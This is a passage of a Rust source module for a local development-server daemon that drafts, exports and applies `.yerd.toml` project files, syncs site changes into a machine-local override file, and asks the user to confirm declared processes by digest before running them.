//! `.yerd.toml` project files: the draft and export replies, the apply job,
//! and the write-back sync that records per-site changes in the machine-local
//! `.yerd.local.toml` beside an existing `.yerd.toml`.
//!
//! The committed file is written only when an apply creates it from given
//! contents and by an explicit export, which then deletes the local one. An
//! apply reads both files, and the local one wins.
//!
//! The schema, merge, plan and delta logic is pure and lives in `yerd_config`; this
//! module resolves sites, reads daemon state and calls the existing handlers.
//! The apply job calls those handlers directly, never through
//! [`crate::ipc_server::respond`], so applying a file never writes its settings
//! back.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;

use sha2::{Digest, Sha256};
use tokio::sync::watch;

use yerd_config::{
    extension_satisfied, newest_matching, normalise_module, plan, service_action, LocalFile,
    PlannedAction, PlannedStep, ProjectError, ProjectFile, ServiceAction, SiteSnapshot, SyncDelta,
    LOCAL_PROJECT_FILE_NAME, PROJECT_FILE_NAME,
};
use yerd_core::site_process::SiteProcess;
use yerd_core::{
    Domain, Language, PhpVersion, ProxyRule, ResponseHeader, Site, SiteKind, UpstreamTarget,
};
use yerd_i18n::tr;
use yerd_ipc::{ErrorCode, JobState, Request, Response, ServiceRunState};
use yerd_php::Downloader;
use yerd_platform::node::InstalledNode;
use yerd_platform::PlatformDirs;

use crate::ipc_server::{canonicalize_dir, handle_mutation, internal, proxy_mutation};
use crate::state::DaemonState;

/// Prefix of an apply-job log line that reports a warning: the item was left
/// alone (or could not be checked) but the job can still succeed.
pub const WARNING_PREFIX: &str = "warning:";

/// Prefix of an apply-job log line that reports a failed item; any one fails
/// the job.
pub const FAILED_PREFIX: &str = "failed:";

/// `sha256:<hex>` of the file's canonical `[[processes]]` block
/// ([`ProjectFile::processes_toml`]), or `None` when it declares no processes.
/// This is the value a user confirms and the site stores as its trust.
#[must_use]
pub fn processes_digest(file: &ProjectFile) -> Option<String> {
    file.processes_toml()
        .map(|text| format!("sha256:{}", hex::encode(Sha256::digest(text.as_bytes()))))
}

/// The digest of the `[[processes]]` block the site at `site` last confirmed.
async fn stored_trust(state: &DaemonState, site: &Site) -> Option<String> {
    let parked_key = site.document_root().to_string_lossy().into_owned();
    let cfg = state.config.lock().await;
    entry_for(
        site.kind() == SiteKind::Linked,
        site.name(),
        &parked_key,
        &cfg.site_processes.linked,
        &cfg.site_processes.parked,
    )
    .and_then(|entry| entry.project_trust.clone())
}

/// The process definitions the site at `site` already runs.
async fn current_processes(state: &DaemonState, site: &Site) -> Vec<SiteProcess> {
    let parked_key = site.document_root().to_string_lossy().into_owned();
    let cfg = state.config.lock().await;
    entry_for(
        site.kind() == SiteKind::Linked,
        site.name(),
        &parked_key,
        &cfg.site_processes.linked,
        &cfg.site_processes.parked,
    )
    .map(|entry| entry.set.processes().to_vec())
    .unwrap_or_default()
}

/// What a site already accepts of a project file's `[[processes]]`: the
/// digest it last confirmed and the definitions it already runs.
#[derive(Debug, Default)]
struct SiteTrust {
    stored: Option<String>,
    current: Vec<SiteProcess>,
}

impl SiteTrust {
    async fn of(state: &DaemonState, site: Option<&Site>) -> Self {
        match site {
            Some(site) => Self {
                stored: stored_trust(state, site).await,
                current: current_processes(state, site).await,
            },
            None => Self::default(),
        }
    }

    /// Whether `file`'s processes need no confirmation: the site confirmed
    /// exactly this block, or every declared process already matches one the
    /// site runs (added through the CLI or app, say), so applying changes
    /// nothing.
    fn trusts(&self, file: &ProjectFile, digest: Option<&str>) -> bool {
        let Some(digest) = digest else {
            return false;
        };
        self.stored.as_deref() == Some(digest)
            || file.processes.iter().all(|p| self.current.contains(p))
    }
}

/// A `ProjectConfig` reply for `file`, with its processes, their digest and
/// whether `trust` (what the site already accepts) covers them.
fn project_config_reply(
    file_path: PathBuf,
    exists: bool,
    site: Option<String>,
    file: &ProjectFile,
    trust: &SiteTrust,
) -> Response {
    Response::ProjectConfig {
        file: file_path,
        exists,
        site,
        name: file.name.clone(),
        contents: file.to_toml(),
        project_processes: Box::new(project_processes(file, trust)),
    }
}

fn project_processes(file: &ProjectFile, trust: &SiteTrust) -> yerd_ipc::ProjectProcesses {
    let digest = processes_digest(file);
    let processes_trusted = trust.trusts(file, digest.as_deref());
    yerd_ipc::ProjectProcesses {
        processes: file
            .processes
            .iter()
            .map(crate::site_processes::spec_of)
            .collect(),
        processes_digest: digest,
        processes_trusted,
    }
}

/// `file`'s processes, their digest and whether the site at `site` already
/// accepts them, as a `ProjectConfig` reply reports them.
pub(crate) async fn processes_for(
    state: &DaemonState,
    site: Option<&Site>,
    file: &ProjectFile,
) -> yerd_ipc::ProjectProcesses {
    project_processes(file, &SiteTrust::of(state, site).await)
}

/// A write-back change derived from one request. Domain requests carry the raw
/// FQDN; [`sync`] converts it under the live TLD.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SyncChange {
    /// A change that needs no conversion.
    Delta(SyncDelta),
    /// A domain added, as the FQDN the request named.
    AddDomain(String),
    /// A domain removed, as the FQDN the request named.
    RemoveDomain(String),
}

/// The site name (lowercased) and change a request writes back to the site's
/// `.yerd.local.toml` when it succeeds, or `None` for a request that never syncs.
#[must_use]
pub fn sync_target(req: &Request) -> Option<(String, SyncChange)> {
    let (site, change) = match req {
        Request::SetPhp { name, version } => (name, SyncChange::Delta(SyncDelta::Php(*version))),
        Request::ClearPhp { name } => (name, SyncChange::Delta(SyncDelta::ClearPhp)),
        Request::SetSecure { name, secure } => {
            (name, SyncChange::Delta(SyncDelta::Secure(*secure)))
        }
        Request::AddDomain { name, domain } | Request::SetPrimaryDomain { name, domain } => {
            (name, SyncChange::AddDomain(domain.clone()))
        }
        Request::RemoveDomain { name, domain } => (name, SyncChange::RemoveDomain(domain.clone())),
        Request::ResetDomains { name } => (name, SyncChange::Delta(SyncDelta::ResetDomains)),
        Request::SetResponseHeader { site, name, value } => (
            site,
            SyncChange::Delta(SyncDelta::SetHeader(ResponseHeader::new(name, value).ok()?)),
        ),
        Request::RemoveResponseHeader { site, name } => (
            site,
            SyncChange::Delta(SyncDelta::RemoveHeader(name.clone())),
        ),
        Request::AddProxyRule { site, prefix, url }
        | Request::UpdateProxyRule { site, prefix, url } => {
            let rule = UpstreamTarget::from_url_str(url)
                .and_then(|target| ProxyRule::new(prefix, target))
                .ok()?;
            (site, SyncChange::Delta(SyncDelta::SetRule(rule)))
        }
        Request::RemoveProxyRule { site, prefix } => (
            site,
            SyncChange::Delta(SyncDelta::RemoveRule(prefix.clone())),
        ),
        Request::SetNodeVersion {
            version,
            site: Some(site),
        } => (
            site,
            SyncChange::Delta(SyncDelta::Node(Some(version.trim().to_owned()))),
        ),
        Request::ClearNodeVersion { site } => (site, SyncChange::Delta(SyncDelta::Node(None))),
        Request::SetSiteProcessSettings {
            site,
            idle_timeout_minutes,
            reset_idle_timeout,
            ..
        } => {
            let minutes = idle_timeout_minutes.filter(|_| !reset_idle_timeout);
            if minutes.is_none() && !reset_idle_timeout {
                return None;
            }
            (site, SyncChange::Delta(SyncDelta::IdleTimeout(minutes)))
        }
        _ => return None,
    };
    Some((site.to_ascii_lowercase(), change))
}

/// Records `change` in the `.yerd.local.toml` of site `site`, creating it when
/// needed, if the folder has a `.yerd.toml`. The committed file itself is never
/// written. When either file is symlinked, oversized, unreadable or invalid,
/// nothing is written. Failures are logged only, so the request's own reply is
/// unaffected.
pub async fn sync(site: &str, change: SyncChange, state: &DaemonState) {
    let (found, tld) = {
        let router = state.router.read().await;
        let Some(found) = router.get(site).cloned() else {
            return;
        };
        (found, router.config().tld().to_owned())
    };
    let root = found.document_root().to_path_buf();
    let Ok(Ok(root)) = blocking(move || std::fs::canonicalize(root)).await else {
        return;
    };
    if !owns_dir(state, &found, &root).await {
        return;
    }
    let Some(delta) = change_to_delta(change, &tld) else {
        return;
    };
    let apex = Domain::apex(found.name());
    let shown = root.join(LOCAL_PROJECT_FILE_NAME).display().to_string();
    let _guard = state.project_file_mutate.lock().await;
    match tokio::task::spawn_blocking(move || write_delta(&root, delta, &apex, &tld)).await {
        Ok(Ok(true)) => tracing::info!(path = %shown, "updated local project file"),
        Ok(Ok(false)) => {}
        Ok(Err(e)) => tracing::warn!(path = %shown, error = %e, "local project file not updated"),
        Err(e) => tracing::warn!(error = %e, "local project file sync task failed"),
    }
}

/// Whether `site` is the one [`find_site_for_dir`] picks for canonical `dir`,
/// so a parked twin of a linked site never writes into the shared file.
async fn owns_dir(state: &DaemonState, site: &Site, dir: &Path) -> bool {
    find_site_for_dir(state, dir)
        .await
        .is_some_and(|owner| owner.name() == site.name() && owner.kind() == site.kind())
}

/// Converts a domain change under `tld`, or `None` for a domain outside it.
fn change_to_delta(change: SyncChange, tld: &str) -> Option<SyncDelta> {
    match change {
        SyncChange::Delta(delta) => Some(delta),
        SyncChange::AddDomain(fqdn) => Domain::parse(&fqdn, tld).ok().map(SyncDelta::AddDomain),
        SyncChange::RemoveDomain(fqdn) => {
            Domain::parse(&fqdn, tld).ok().map(SyncDelta::RemoveDomain)
        }
    }
}

/// Records `delta` in the local file of `dir` as a difference from its
/// committed file, and reports whether anything was written.
fn write_delta(
    dir: &Path,
    delta: SyncDelta,
    apex: &Domain,
    tld: &str,
) -> Result<bool, ProjectError> {
    let Some(committed) = ProjectFile::load(&dir.join(PROJECT_FILE_NAME))? else {
        return Ok(false);
    };
    let path = dir.join(LOCAL_PROJECT_FILE_NAME);
    let mut local = LocalFile::load(&path)?.unwrap_or_default();
    if !local.apply_delta(delta, &committed, apex, tld) {
        return Ok(false);
    }
    local.save(&path)?;
    Ok(true)
}

/// Reply to `ProjectConfigDraft`: the directory's `.yerd.toml` if present,
/// else a draft from the site at that directory, else defaults.
pub async fn draft(path: &Path, state: &DaemonState) -> Response {
    let dir = match resolve_dir(path, state.lang()).await {
        Ok(dir) => dir,
        Err(resp) => return resp,
    };
    let file_path = dir.join(PROJECT_FILE_NAME);
    let site = find_site_for_dir(state, &dir).await;
    let existing = match load(&file_path).await {
        Ok(existing) => existing,
        Err(e) => return project_error(&e),
    };
    let (file, exists) = match (existing, &site) {
        (Some(file), _) => (file, true),
        (None, Some(site)) => (
            ProjectFile::from_snapshot(&snapshot(state, site).await, None, false),
            false,
        ),
        (None, None) => (default_file(&dir, state).await, false),
    };
    let trust = SiteTrust::of(state, site.as_ref()).await;
    project_config_reply(
        file_path,
        exists,
        site.map(|s| s.name().to_owned()),
        &file,
        &trust,
    )
}

/// Reply to `ExportProjectConfig`: write the site's current settings into its
/// `.yerd.toml`, then delete its `.yerd.local.toml`. The file's `name`,
/// services, extensions and processes are kept, as is a Node selector (the
/// local one first) that still resolves to the stored preference. An invalid
/// local file refuses the export. If deleting it fails, `.yerd.toml` is already
/// written and exporting again is safe. A parked twin that shares its folder
/// with a linked site is refused: the file belongs to the linked one. So is a
/// site that does not serve `dir`, when the caller names one. Exporting from a
/// git worktree leaves the committed name and domains alone, and a local file
/// that says its database is isolated keeps saying so.
pub async fn export(site: &str, dir: Option<&Path>, state: &DaemonState) -> Response {
    let root = match crate::ipc_server::site_project_root(state, site).await {
        Ok(root) => root,
        Err(resp) => return resp,
    };
    if let Some(dir) = dir {
        match resolve_dir(dir, state.lang()).await {
            Ok(expected) if expected == root => {}
            Ok(expected) => return site_moved(state, site, &expected),
            Err(resp) => return resp,
        }
    }
    let Some(found) = find_site_for_dir(state, &root).await else {
        return Response::Error {
            code: ErrorCode::NotFound,
            message: tr!(
                state.lang(),
                "daemon-project-no-site-at",
                path = root.display().to_string()
            ),
        };
    };
    if !found.name().eq_ignore_ascii_case(site) {
        return Response::Error {
            code: ErrorCode::InvalidPath,
            message: tr!(
                state.lang(),
                "daemon-project-belongs-to-site",
                path = root.display().to_string(),
                site = found.name()
            ),
        };
    }
    let installed = installed_node(state).await;
    let file_path = root.join(PROJECT_FILE_NAME);
    let local_path = root.join(LOCAL_PROJECT_FILE_NAME);
    let _guard = state.project_file_mutate.lock().await;
    let Some(found) = state.router.read().await.get(found.name()).cloned() else {
        return Response::Error {
            code: ErrorCode::NotFound,
            message: tr!(state.lang(), "daemon-project-no-site-named", name = site),
        };
    };
    let current_root = found.document_root().to_path_buf();
    let still_here = blocking(move || std::fs::canonicalize(current_root).ok())
        .await
        .ok()
        .flatten()
        .is_some_and(|p| p == root);
    if !still_here {
        return site_moved(state, found.name(), &root);
    }
    let snap = snapshot(state, &found).await;
    let local = match load_local(&local_path).await {
        Ok(local) => local,
        Err(e) => return project_error(&e),
    };
    let committed = match load(&file_path).await {
        Ok(committed) => committed.unwrap_or_default(),
        Err(e) => return project_error(&e),
    };
    let existing = committed.clone().with_local(&local);
    let matches = node_matches(
        &installed,
        existing.node.as_deref(),
        snap.node_pref.as_deref(),
    );
    let mut file = ProjectFile::from_snapshot(&snap, Some(&existing), matches);
    if is_worktree(state, &root).await {
        file.name = committed.name;
        file.domains = committed.domains;
    }
    if let Err(e) = save(&file_path, file.clone()).await {
        return project_error(&e);
    }
    if let Err(e) = clear_local(&local_path, local.db_isolated).await {
        return project_error(&e);
    }
    let trust = SiteTrust::of(state, Some(&found)).await;
    project_config_reply(
        file_path,
        true,
        Some(found.name().to_owned()),
        &file,
        &trust,
    )
}

/// The refusal for a `site` that does not serve `dir`.
fn site_moved(state: &DaemonState, site: &str, dir: &Path) -> Response {
    Response::Error {
        code: ErrorCode::InvalidPath,
        message: tr!(
            state.lang(),
            "daemon-project-site-moved",
            site = site,
            path = dir.display().to_string()
        ),
    }
}

/// Reply to `ApplyProjectConfig`: validate synchronously (writing the wizard's
/// `contents` first when given), then start the apply job for that file with
/// the folder's `.yerd.local.toml` merged over it. The file's
/// `[[processes]]` are imported only when `trust_processes` (the digest the
/// user confirmed) or the site's stored trust matches the file being applied.
pub async fn start_apply(
    path: PathBuf,
    contents: Option<String>,
    trust_processes: Option<String>,
    state: Arc<DaemonState>,
) -> Response {
    let prepared = match prepare(&path, contents, trust_processes, &state).await {
        Ok(prepared) => prepared,
        Err(resp) => return resp,
    };
    let dl: Arc<dyn Downloader> = Arc::new(crate::network::downloader(&state).await);
    spawn_apply(prepared, state, dl).await
}

/// A validated project file, local overrides merged in, and the site name its apply reserves; the job
/// applies exactly this, never a re-read of the files.
pub(crate) struct Prepared {
    dir: PathBuf,
    file: ProjectFile,
    name: String,
    owner: Option<String>,
    trust: ProcessTrust,
    /// What the user should know about a file applied to a git worktree.
    notes: Vec<String>,
}

/// Whether an apply may import the file's `[[processes]]`, decided once in
/// [`prepare`] from the digest of the exact file the job applies.
#[derive(Debug, Clone, PartialEq, Eq)]
enum ProcessTrust {
    /// The file declares no processes.
    NoProcesses,
    /// The site already stores this digest.
    Stored,
    /// The user confirmed this digest for this apply; record it afterwards.
    Confirmed(String),
    /// Neither matches: skip the processes and warn.
    Untrusted,
}

impl ProcessTrust {
    fn decide(digest: Option<String>, stored: Option<&str>, confirmed: Option<&str>) -> Self {
        match digest {
            None => Self::NoProcesses,
            Some(d) if stored == Some(d.as_str()) => Self::Stored,
            Some(d) if confirmed == Some(d.as_str()) => Self::Confirmed(d),
            Some(_) => Self::Untrusted,
        }
    }

    fn allows_processes(&self) -> bool {
        matches!(self, Self::Stored | Self::Confirmed(_))
    }
}

pub(crate) async fn prepare(
    path: &Path,
    contents: Option<String>,
    trust_processes: Option<String>,
    state: &DaemonState,
) -> Result<Prepared, Response> {
    prepare_named(path, contents, trust_processes, None, state).await
}

/// [`prepare`], with `fallback_name` used instead of the folder's slug when
/// the file declares no `name` and no site serves the folder yet. The bulk
/// import passes the other tool's name, which is what its plan shows.
pub(crate) async fn prepare_named(
    path: &Path,
    contents: Option<String>,
    trust_processes: Option<String>,
    fallback_name: Option<String>,
    state: &DaemonState,
) -> Result<Prepared, Response> {
    let dir = resolve_dir(path, state.lang()).await?;
    let tld = state.router.read().await.config().tld().to_owned();
    let requested = contents
        .map(|text| {
            let file = ProjectFile::from_toml(&text)?;
            file.validate_for_tld(&tld)?;
            Ok(file)
        })
        .transpose()
        .map_err(|e: ProjectError| project_error(&e))?;
    let file = merged_file(&dir, requested, &tld, state).await?;
    file.validate_for_tld(&tld).map_err(|e| project_error(&e))?;
    let (file, notes) = if is_worktree(state, &dir).await {
        worktree_file(state.lang(), file)
    } else {
        (file, Vec::new())
    };
    let owner_site = find_site_for_dir(state, &dir).await;
    let stored = match &owner_site {
        Some(site) => stored_trust(state, site).await,
        None => None,
    };
    let trust = ProcessTrust::decide(
        processes_digest(&file),
        stored.as_deref(),
        trust_processes.as_deref(),
    );
    let owner = owner_site.map(|site| site.name().to_owned());
    let name = match (file.name.clone(), owner.clone()) {
        (Some(name), _) => name,
        (None, Some(site)) => site,
        (None, None) => {
            fallback_name
                .or_else(|| folder_slug(&dir))
                .ok_or_else(|| Response::Error {
                    code: ErrorCode::InvalidPath,
                    message: tr!(
                        state.lang(),
                        "daemon-project-no-name",
                        path = dir.display().to_string(),
                        file = PROJECT_FILE_NAME
                    ),
                })?
        }
    };
    Ok(Prepared {
        dir,
        file,
        name,
        owner,
        trust,
        notes,
    })
}

/// Whether the canonical folder `dir` is a registered git worktree.
async fn is_worktree(state: &DaemonState, dir: &Path) -> bool {
    let cfg = state.config.lock().await;
    cfg.worktrees.contains_key(&*dir.to_string_lossy())
}

/// The file as it applies to a worktree, and the warnings about it: the keys
/// left out because they belong to the main checkout's site, and path rules
/// that reach the same target as the main site's.
fn worktree_file(lang: Language, file: ProjectFile) -> (ProjectFile, Vec<String>) {
    let (file, dropped) = file.for_worktree();
    let mut notes: Vec<String> = dropped
        .into_iter()
        .map(|key| tr!(lang, "daemon-worktree-project-key-ignored", key = key))
        .collect();
    notes.extend(file.proxy_rules.iter().map(|rule| {
        tr!(
            lang,
            "daemon-worktree-rule-shared",
            prefix = rule.prefix(),
            url = rule.target().to_string()
        )
    }));
    (file, notes)
}

/// The file an apply of `dir` uses: the committed `.yerd.toml`, or `requested`
/// after writing it as a new one, with the local overrides merged on top. The
/// file lock covers every read, since an export deletes the local file, and an
/// invalid local file is refused before anything is written.
async fn merged_file(
    dir: &Path,
    requested: Option<ProjectFile>,
    tld: &str,
    state: &DaemonState,
) -> Result<ProjectFile, Response> {
    let file_path = dir.join(PROJECT_FILE_NAME);
    let exists = || Response::Error {
        code: ErrorCode::AlreadyExists,
        message: tr!(
            state.lang(),
            "daemon-project-file-exists",
            path = file_path.display().to_string()
        ),
    };
    let create = requested.is_some();
    let _guard = state.project_file_mutate.lock().await;
    let committed = match requested {
        Some(file) => {
            let probe = file_path.clone();
            if blocking(move || std::fs::symlink_metadata(probe).is_ok()).await? {
                return Err(exists());
            }
            file
        }
        None => load(&file_path)
            .await
            .map_err(|e| project_error(&e))?
            .ok_or_else(|| Response::Error {
                code: ErrorCode::NotFound,
                message: tr!(
                    state.lang(),
                    "daemon-project-no-file",
                    file = PROJECT_FILE_NAME,
                    path = dir.display().to_string()
                ),
            })?,
    };
    let local = load_local(&dir.join(LOCAL_PROJECT_FILE_NAME))
        .await
        .map_err(|e| project_error(&e))?;
    local.validate_for_tld(tld).map_err(|e| project_error(&e))?;
    if create {
        match save_new(&file_path, committed.clone()).await {
            Ok(()) => {}
            Err(ProjectError::AlreadyExists { .. }) => return Err(exists()),
            Err(e) => return Err(project_error(&e)),
        }
    }
    Ok(committed.with_local(&local))
}

async fn spawn_apply(
    prepared: Prepared,
    state: Arc<DaemonState>,
    dl: Arc<dyn Downloader>,
) -> Response {
    let (job_id, cancel_rx) = state.jobs.create().await;
    let id = job_id.clone();
    tokio::spawn(async move {
        run_job(id, prepared, state, dl, cancel_rx).await;
    });
    Response::JobStarted { job_id }
}

/// How one apply ended. The bulk import maps each site's outcome to log
/// lines instead of finishing the job.
pub(crate) enum Outcome {
    /// Every step ran; `failed` items failed.
    Done {
        /// How many items failed.
        failed: usize,
    },
    /// The job was cancelled.
    Cancelled,
    /// The apply could not start or link the site.
    Fatal(String),
}

async fn run_job(
    id: String,
    prepared: Prepared,
    state: Arc<DaemonState>,
    dl: Arc<dyn Downloader>,
    cancel_rx: watch::Receiver<bool>,
) {
    let outcome = apply_in_job(&id, prepared, &state, &dl, &cancel_rx, None).await;
    match outcome {
        Outcome::Done { failed: 0 } => {
            state.jobs.set_phase(&id, "Done").await;
            state.jobs.finish(&id, JobState::Succeeded, None).await;
        }
        Outcome::Done { failed } => {
            let message = tr!(state.lang(), "daemon-project-items-failed", count = failed);
            state
                .jobs
                .finish(&id, JobState::Failed, Some(message))
                .await;
        }
        Outcome::Cancelled => {
            state
                .jobs
                .push_log(&id, tr!(state.lang(), "daemon-project-cancelled"))
                .await;
            state.jobs.finish(&id, JobState::Cancelled, None).await;
        }
        Outcome::Fatal(message) => {
            state.jobs.push_log(&id, format!("error: {message}")).await;
            state
                .jobs
                .finish(&id, JobState::Failed, Some(message))
                .await;
        }
    }
}

/// Applies one prepared file inside an existing job without finishing it.
/// With `site_label`, every line names the site after its status prefix
/// (`warning: acme: ...`), so the `warning:`/`failed:` prefixes stay first.
/// A name another apply holds is [`Outcome::Fatal`].
pub(crate) async fn apply_in_job(
    id: &str,
    prepared: Prepared,
    state: &Arc<DaemonState>,
    dl: &Arc<dyn Downloader>,
    cancel_rx: &watch::Receiver<bool>,
    site_label: Option<&str>,
) -> Outcome {
    let Prepared {
        dir,
        file,
        name,
        owner,
        trust,
        notes,
    } = prepared;
    for note in notes {
        let line = labelled(site_label, WARNING_PREFIX, &note);
        state.jobs.push_log(id, line).await;
    }
    let reserved: Vec<String> = std::iter::once(name.clone())
        .chain(owner.filter(|o| *o != name))
        .collect();
    if !reserve_all(state, &reserved).await {
        return Outcome::Fatal(tr!(
            state.lang(),
            "daemon-project-name-busy",
            name = name.as_str()
        ));
    }
    let target = ApplyTarget {
        dir: &dir,
        file: &file,
        name: &name,
        trust: &trust,
    };
    let outcome = run_apply(id, target, state, dl, cancel_rx, site_label).await;
    release_all(state, &reserved).await;
    outcome
}

fn is_cancelled(cancel_rx: &watch::Receiver<bool>) -> bool {
    *cancel_rx.borrow()
}

/// What one apply job applies, borrowed from its [`Prepared`].
struct ApplyTarget<'a> {
    dir: &'a Path,
    file: &'a ProjectFile,
    name: &'a str,
    trust: &'a ProcessTrust,
}

async fn run_apply(
    id: &str,
    target: ApplyTarget<'_>,
    state: &Arc<DaemonState>,
    dl: &Arc<dyn Downloader>,
    cancel_rx: &watch::Receiver<bool>,
    site_label: Option<&str>,
) -> Outcome {
    let ApplyTarget {
        dir,
        file,
        name,
        trust,
    } = target;
    if is_cancelled(cancel_rx) {
        return Outcome::Cancelled;
    }
    let mut ap = Applier {
        id,
        state,
        dl,
        counts: Counts::default(),
        processes_allowed: trust.allows_processes(),
        processes_skipped: 0,
        processes_failed: false,
        label: site_label,
    };
    state.jobs.set_phase(id, "Linking").await;
    let site = match ap.resolve_site(file, dir, name).await {
        Ok(site) => site,
        Err(message) => return Outcome::Fatal(message),
    };
    let site_name = site.name().to_owned();
    let snap = snapshot(state, &site).await;
    let installed = installed_node(state).await;
    let node_unchanged = node_matches(&installed, file.node.as_deref(), snap.node_pref.as_deref());
    let tld = state.router.read().await.config().tld().to_owned();
    state.jobs.set_phase(id, "Applying").await;
    for step in plan(file, Some(&snap), node_unchanged) {
        if is_cancelled(cancel_rx) {
            return Outcome::Cancelled;
        }
        ap.step(&site_name, dir, &tld, step).await;
    }
    ap.order_processes(&site_name, file).await;
    ap.finish_processes(&site_name, trust).await;
    if is_cancelled(cancel_rx) {
        return Outcome::Cancelled;
    }
    if !ap.services(&file.services, cancel_rx).await {
        return Outcome::Cancelled;
    }
    if !ap.extensions(&site_name, &file.extensions, cancel_rx).await {
        return Outcome::Cancelled;
    }
    let c = &ap.counts;
    let summary = tr!(
        state.lang(),
        "daemon-project-done",
        applied = c.applied,
        unchanged = c.unchanged,
        warnings = c.warnings,
        failed = c.failed
    );
    ap.line(labelled(site_label, "", &summary)).await;
    Outcome::Done { failed: c.failed }
}

#[derive(Default)]
struct Counts {
    applied: usize,
    unchanged: usize,
    warnings: usize,
    failed: usize,
}

/// What [`Applier::available_labels`] found for one service.
enum AvailableLabels {
    Ready(Vec<String>),
    Failed,
    Cancelled,
}

struct Applier<'a> {
    id: &'a str,
    state: &'a Arc<DaemonState>,
    dl: &'a Arc<dyn Downloader>,
    counts: Counts,
    processes_allowed: bool,
    processes_skipped: usize,
    processes_failed: bool,
    label: Option<&'a str>,
}

/// A job line: the status `prefix` (empty for progress) first, then the
/// site label when the bulk import set one, then the text.
pub(crate) fn labelled(label: Option<&str>, prefix: &str, text: &str) -> String {
    let lead = if prefix.is_empty() {
        String::new()
    } else {
        format!("{prefix} ")
    };
    match label {
        Some(site) => format!("{lead}{site}: {text}"),
        None => format!("{lead}{text}"),
    }
}

impl Applier<'_> {
    fn lang(&self) -> Language {
        self.state.lang()
    }

    async fn line(&self, line: String) {
        self.state.jobs.push_log(self.id, line).await;
    }

    async fn applied(&mut self, verb: Verb, what: impl std::fmt::Display) {
        self.counts.applied += 1;
        let lang = self.lang();
        let verb = match verb {
            Verb::Applied => tr!(lang, "daemon-project-verb-applied"),
            Verb::Installed => tr!(lang, "daemon-project-verb-installed"),
            Verb::Started => tr!(lang, "daemon-project-verb-started"),
        };
        self.line(labelled(self.label, "", &format!("{verb}: {what}")))
            .await;
    }

    async fn unchanged(&mut self, what: impl std::fmt::Display) {
        self.counts.unchanged += 1;
        let verb = tr!(self.lang(), "daemon-project-verb-unchanged");
        self.line(labelled(self.label, "", &format!("{verb}: {what}")))
            .await;
    }

    async fn warn(&mut self, what: impl std::fmt::Display) {
        self.counts.warnings += 1;
        self.line(labelled(self.label, WARNING_PREFIX, &what.to_string()))
            .await;
    }

    async fn fail(&mut self, what: impl std::fmt::Display) {
        self.counts.failed += 1;
        self.line(labelled(self.label, FAILED_PREFIX, &what.to_string()))
            .await;
    }

    async fn report(&mut self, label: String, resp: Response) -> bool {
        match resp {
            Response::Ok => {
                self.applied(Verb::Applied, label).await;
                true
            }
            Response::Error {
                code: ErrorCode::AlreadyExists,
                message,
            } => {
                self.warn(tr!(
                    self.lang(),
                    "daemon-project-skipped",
                    label = label,
                    message = message
                ))
                .await;
                false
            }
            Response::Error { message, .. } => {
                self.fail(format!("{label}: {message}")).await;
                false
            }
            other => {
                self.fail(unexpected(self.lang(), &label, &other)).await;
                false
            }
        }
    }

    async fn resolve_site(
        &mut self,
        file: &ProjectFile,
        dir: &Path,
        name: &str,
    ) -> Result<Site, String> {
        let state = self.state;
        match find_site_for_dir(state, dir).await {
            None => {
                link(state, name, dir).await?;
                self.applied(
                    Verb::Applied,
                    tr!(self.lang(), "daemon-project-linked", name = name),
                )
                .await;
            }
            Some(site) if site.kind() == SiteKind::Linked => {
                match &file.name {
                    Some(declared) if declared != site.name() => {
                        self.warn(tr!(
                            self.lang(),
                            "daemon-project-linked-as",
                            site = site.name(),
                            declared = declared.as_str()
                        ))
                        .await;
                    }
                    _ => {
                        self.unchanged(tr!(self.lang(), "daemon-project-site", name = site.name()))
                            .await;
                    }
                }
                return Ok(site);
            }
            Some(parked) => match &file.name {
                Some(declared) if declared != parked.name() => {
                    if let Err(message) = link(state, declared, dir).await {
                        self.fail(tr!(
                            self.lang(),
                            "daemon-project-link-as-failed",
                            name = declared.as_str(),
                            message = message
                        ))
                        .await;
                        return Ok(parked);
                    }
                    self.applied(
                        Verb::Applied,
                        tr!(
                            self.lang(),
                            "daemon-project-linked",
                            name = declared.as_str()
                        ),
                    )
                    .await;
                    self.keep_parked_settings(file, declared, &parked).await;
                }
                _ => {
                    self.unchanged(tr!(
                        self.lang(),
                        "daemon-project-site",
                        name = parked.name()
                    ))
                    .await;
                    return Ok(parked);
                }
            },
        }
        find_site_for_dir(state, dir).await.ok_or_else(|| {
            tr!(
                self.lang(),
                "daemon-project-not-routed",
                path = dir.display().to_string()
            )
        })
    }

    async fn keep_parked_settings(&mut self, file: &ProjectFile, name: &str, parked: &Site) {
        let Some(linked) = self.state.router.read().await.get(name).cloned() else {
            return;
        };
        if file.php.is_none()
            && parked.php_pinned()
            && (!linked.php_pinned() || linked.php() != parked.php())
        {
            let resp = handle_mutation(
                Request::SetPhp {
                    name: name.to_owned(),
                    version: parked.php(),
                },
                self.state,
            )
            .await;
            self.report(
                tr!(
                    self.lang(),
                    "daemon-project-kept-from-parked",
                    what = format!("PHP {}", parked.php())
                ),
                resp,
            )
            .await;
        }
        if file.secure.is_none() && linked.secure() != parked.secure() {
            let resp = handle_mutation(
                Request::SetSecure {
                    name: name.to_owned(),
                    secure: parked.secure(),
                },
                self.state,
            )
            .await;
            self.report(
                tr!(
                    self.lang(),
                    "daemon-project-kept-from-parked",
                    what = https_label(self.lang(), parked.secure())
                ),
                resp,
            )
            .await;
        }
        let key = parked.document_root().to_string_lossy().into_owned();
        let web_root = self
            .state
            .config
            .lock()
            .await
            .overrides
            .get(&key)
            .and_then(|o| o.web_root.clone());
        if let Some(rel) = web_root.filter(|rel| linked.web_subpath() != Path::new(rel)) {
            let resp = handle_mutation(
                Request::SetWebRoot {
                    name: name.to_owned(),
                    path: Some(rel.clone()),
                },
                self.state,
            )
            .await;
            let shown = if rel.is_empty() { "." } else { rel.as_str() };
            self.report(
                tr!(
                    self.lang(),
                    "daemon-project-kept-from-parked",
                    what = tr!(self.lang(), "daemon-project-web-root", path = shown)
                ),
                resp,
            )
            .await;
        }
    }

    async fn step(&mut self, site: &str, dir: &Path, tld: &str, step: PlannedStep) {
        let PlannedStep { action, needed } = step;
        match action {
            PlannedAction::Link { .. } => {}
            PlannedAction::Php(version) => self.php(site, version, needed).await,
            PlannedAction::Secure(secure) => {
                let label = https_label(self.lang(), secure);
                let req = Request::SetSecure {
                    name: site.to_owned(),
                    secure,
                };
                self.mutation(label, req, needed).await;
            }
            PlannedAction::Domain(domain) => {
                let fqdn = domain.to_fqdn(tld);
